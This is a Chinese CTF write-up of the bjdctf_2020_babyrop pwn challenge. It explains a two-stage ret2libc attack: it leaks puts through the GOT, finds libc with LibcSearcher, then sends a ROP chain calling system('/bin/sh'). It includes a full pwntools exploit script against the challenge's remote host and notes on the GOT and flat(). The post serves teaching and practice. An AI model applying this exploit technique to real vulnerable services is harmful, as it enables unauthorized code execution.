---
title: pwn解题-bjdctf_2020_babyrop
date: 2026-12-08 03:45:28
updated: 2026-12-08 03:54:45
description: NX 开启、No PIE 的 64 位栈溢出，但程序里没有 system 也没有 /bin/sh：先用 pop rdi; ret 泄露 puts 的 GOT 真实地址，靠 LibcSearcher 定位 libc 基址，再返回 main 跑第二条 ROP 链调 system("/bin/sh") 拿 shell。
categories: CTF
tags:
  - pwn
  - stack-overflow
  - ret2libc
---

文件

```text
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=ebe33bb41cb0dcdde518b9dfb38eb03a104ee0b7, not stripped
```

```bash
checksec file chall
```

```text
RELRO          Stack Canary     CFI      NX          PIE           RPATH     RUNPATH     Symbols     SafeStack           Stack Clash  W^X Seg  Selfrando     Sanitizers  FORTIFY Lvl  GLIBCXX Assert  FORTIFY  Fortified  Fortifiable  Name
Partial RELRO  No Canary Found  Unknown  NX enabled  PIE Disabled  No RPATH  No RUNPATH  72 symbols  No SafeStack Found  No Probes    Enabled  No Selfrando  None        Unknown      Unknown         No       0          0            chall
```

ghidra

main函数:

![main 函数反编译](/images/posts/bjdctf_2020_babyrop/image.png)

看init（param_1）

![init 函数反编译](/images/posts/bjdctf_2020_babyrop/image-2.png)

看vuln（）

![vuln 函数反编译](/images/posts/bjdctf_2020_babyrop/image-1.png)

因为 NO PIE 所以主程序的地址是固定的
ROP需要的gadget地址从主程序中就可以获得
可以看到的是主程序没有导入system，也没有/bin/sh。我们要使用的是 libc 内部的地址
主程序：puts、read 等 PLT/GOT 地址固定
libc：system、/bin/sh 的真实地址随 ASLR 改变

所以我们要先泄露一个 libc 函数地址
原因：同一个 libc 文件中，符号相对于基址的偏移固定

怎么找到libc的基址
程序已经调用了puts。那么就可以利用
puts@plt
puts@got

做好区分：

| 名称 | 含义 | 地址是否固定 |
| --- | --- | --- |
| puts@plt | 主程序中调用 puts 的跳板 | No PIE 下固定 |
| puts@got | 保存 puts 真实运行时地址的内存位置 | 位置固定 |
| puts@got 中的内容 | libc 中 puts 的真实地址 | 随 ASLR 改变 |

puts 会把 GOT 项中的指针字节当作字符输出，直到遇见 \x00.
所以我们通过实现一次puts(puts_got)拿到地址

第一次read的时候我们得到了libc地址，我们还需要一次read发送ROP链
因此还要返回main函数一次
elf.sym['main']

第一阶段的完整过程就是

```text
vuln 返回
→ pop rdi ; ret
→ rdi = puts@got
→ puts(puts@got)
→ 输出 puts 的真实地址
→ 返回 main
→ 再次进入 vuln
→ 等待第二次输入
```

如何处理泄露结果并计算 libc
64 位用户态地址通常只有低 6 字节有效，因此接收到一行信息后，需要补到 8 字节

```python
leak = p.recvline(drop=True)
```

drop=True：关键参数，丢掉末尾的换行符 \n（drop 默认是 False，会把 \n 一起留下，6 字节变成 7 字节），这样拿到的就是干净的 6 字节

```python
leaked_puts = u64(leak.ljust(8, b'\x00'))
```

将泄露出来的原始字节流还原为 64 位整数内存地址的标准操作

手上没有对应版本的 libc，就用 LibcSearcher 根据泄露的 puts 地址去查，再拿它给的偏移算基址

```python
libc = LibcSearcher('puts', leaked_puts)
libc_base = leaked_puts - libc.dump('puts')
system = libc_base + libc.dump('system')
binsh = libc_base + libc.dump('str_bin_sh')
```

有了地址后就简单了

写exploit

```python
from pwn import *
from LibcSearcher import LibcSearcher

# 全局环境初始化配置
context.log_level = 'info'
elf = context.binary = ELF('./chall', checksec=False)

HOST = '2a802ea56f79c4d29a92d154.tcp-ctf2.dasctf.com'
p = remote(HOST, 9999, ssl=True, sni=HOST)

pop_rdi = 0x400733
ret = 0x400734

# 第一次溢出：泄露 puts，并返回 main
payload1 = flat(
    b'A' * 40,
    pop_rdi,
    elf.got['puts'],
    elf.plt['puts'],
    elf.sym['main']
)

p.sendlineafter(b'story!\n', payload1)

leak = p.recvline(drop=True)
leaked_puts = u64(leak.ljust(8, b'\x00'))

# 根据泄露的 puts 地址查询 libc 数据库
libc = LibcSearcher('puts', leaked_puts)

# 查询符号偏移，再计算运行时地址
libc_base = leaked_puts - libc.dump('puts')
system = libc_base + libc.dump('system')
binsh = libc_base + libc.dump('str_bin_sh')

# 第二次溢出：system("/bin/sh")
# 这里比第一条链多塞了一个 ret，是给 system 做栈对齐
# system 内部用到 movaps，要求栈 16 字节对齐，不加会在 system 里崩掉
payload2 = flat(
    b'A' * 40,
    ret,
    pop_rdi,
    binsh,
    system
)

p.sendlineafter(b'story!\n', payload2)
p.interactive()
```

知识点小汇总：

1.
全局偏移表（Global Offset Table, GOT）是 Linux ELF 可执行文件与动态链接库中用于实现位置无关代码（PIC）和延迟绑定（Lazy Binding）的核心数据结构，本质上是一张存放在可读写数据段（.got 和 .got.plt 节）中的指针数组。
现代操作系统为了安全（ASLR 地址空间布局随机化）和内存复用，每次运行程序时，libc.so.6 等共享库被加载到内存中的基地址都是随机且不固定的。
编译器把所有外部符号（函数、全局变量）的真实内存地址剥离出来，集中放到一块可读写的内存区域——这就是 GOT。代码段只需要固定访问 GOT 表中的对应表项（相对偏移在编译时就已确定），而动态链接器（ld-linux.so）则在运行时负责把 libc 中的真实地址填进 GOT 表里。

2.
flat() 是 pwntools 库中用于数据打包与拼接的核心辅助函数
1. 核心机制与转换规则
在构造底层二进制输入或 ROP 链时，不同元素需要按目标架构的字节序（端序，Endianness）和字长进行编码。flat() 会根据全局上下文（context.arch / context.bits / context.endian）自动处理这些转换：

整数（int）：自动调用 pack() 函数，按当前上下文设定的字长（如 64 位下转为 8 字节，32 位下转为 4 字节）和小端序打包成字节串。

字节串（bytes）或字符串（str）：直接保留原字节序列（字符串默认转为 UTF-8 字节），不做字长补齐。

嵌套结构（list / tuple / dict）：递归展开（“拍平”，即 flat 的字面含义）内部的每一个元素，逐个打包后按顺序拼接。
2. 代码对比：使用 flat() 前后

Python

```python
context.arch = 'amd64'  # 设定为 64 位架构

payload = b'A' * offset \
        + p64(ret) \
        + p64(pop_rdi) \
        + p64(elf.got['puts']) \
        + p64(elf.plt['puts']) \
        + p64(elf.sym['main'])
```

Python

```python
context.arch = 'amd64'  # 必须先设置架构，flat 才知道按 64 位(8字节)还是 32 位(4字节)打包

payload = flat([
    b'A' * offset,
    ret,
    pop_rdi,
    elf.got['puts'],
    elf.plt['puts'],
    elf.sym['main']
])
# 注：新版 pwntools 中，flat() 也支持直接传入多个位置参数，即 flat(a, b, c) 等价于 flat([a, b,c])
```

3.
64 位用户态地址通常只有低 6 字节有效；在 32 位架构（如 x86 / i386）下，用户态虚拟地址全部 4 个字节（32 位）都是有效的
